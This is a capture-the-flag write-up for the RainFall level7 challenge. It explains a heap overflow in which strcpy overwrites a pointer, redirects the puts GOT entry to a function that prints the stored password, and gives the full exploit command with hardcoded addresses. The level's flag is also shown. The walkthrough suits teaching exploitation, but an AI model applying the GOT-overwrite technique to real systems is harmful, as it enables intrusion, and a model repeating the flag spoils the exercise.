# Level 7 Exploit – GOT Overwrite via Heap Overflow

---

```text
README: Level 7 Exploit – GOT Overwrite via Heap Overflow
Vulnerability Analysis

Target: ./level7 (SetUID Level 8) 


Vulnerability Type: Heap-based Buffer Overflow / Arbitrary Write (Write-What-Where) 

Binary Protections:


ASLR: Disabled 


NX: Disabled 


RELRO: No RELRO (The Global Offset Table is writable) 


The Flaw: The program allocates two structures on the heap, each containing a pointer to another 8-byte buffer. It then uses strcpy to copy user arguments argv[1] and argv[2] into these allocated buffers. Since strcpy lacks bounds checking, the first copy can overflow the first buffer to overwrite the pointer in the second structure.

Attack Strategy
1. Identify the Target Address

Action: Find the address of function m(). Why: The binary reads the Level 8 password into a global variable c, but never prints it. Function m() is designed to print c using printf. Redirecting execution here reveals the flag.


Target Address: 0x080484f4 

2. Identify the "Where" (GOT Entry)

Action: Find the Global Offset Table (GOT) entry for puts. Why: Because "No RELRO" is active, we can overwrite the GOT entry of a function that hasn't been called yet. The program calls puts("~~") at the very end. If we overwrite the puts GOT entry with the address of m(), the program will execute m() instead of puts.


GOT Address for puts: 0x08049928 

3. Calculate the Heap Offset

Action: Determine the distance between ptr->field_4 and p->field_4. Why: We need to know how many bytes to write in argv[1] before we reach the pointer stored in the second structure. In this environment, the gap is 20 bytes.
You can confirm this 20‑byte gap by running under `gdb`, printing the heap pointers for both structures, and subtracting their addresses (for example, with `p ptr->field_4` and `p p->field_4`).

Execution
We provide two arguments:

Argument 1 (The "Where"): 20 bytes of padding + the address of the puts GOT entry. This overwrites the pointer in the second structure. 

Argument 2 (The "What"): The address of function m(). The second strcpy will take this value and write it to the location specified by our hijacked pointer (the GOT).

level7@RainFall:~$ ./level7 $(python -c 'print "A"*20 + "\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')

level7@RainFall:~$ ./level7 $(python -c 'print "A"*20 + "\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
5684af5cb4c8679958be4abe6373147ab52d95768e047820bf382e44fa8d8fb9
 - 1771012350
```

In this command:

- The first argument (`"A"*20 + "\x28\x99\x04\x08"`) overwrites the second structure’s pointer with the address of the `puts` GOT entry (`0x08049928`).
- The second argument (`"\xf4\x84\x04\x08"`) is the address of `m`, which `strcpy` then writes into that GOT entry.
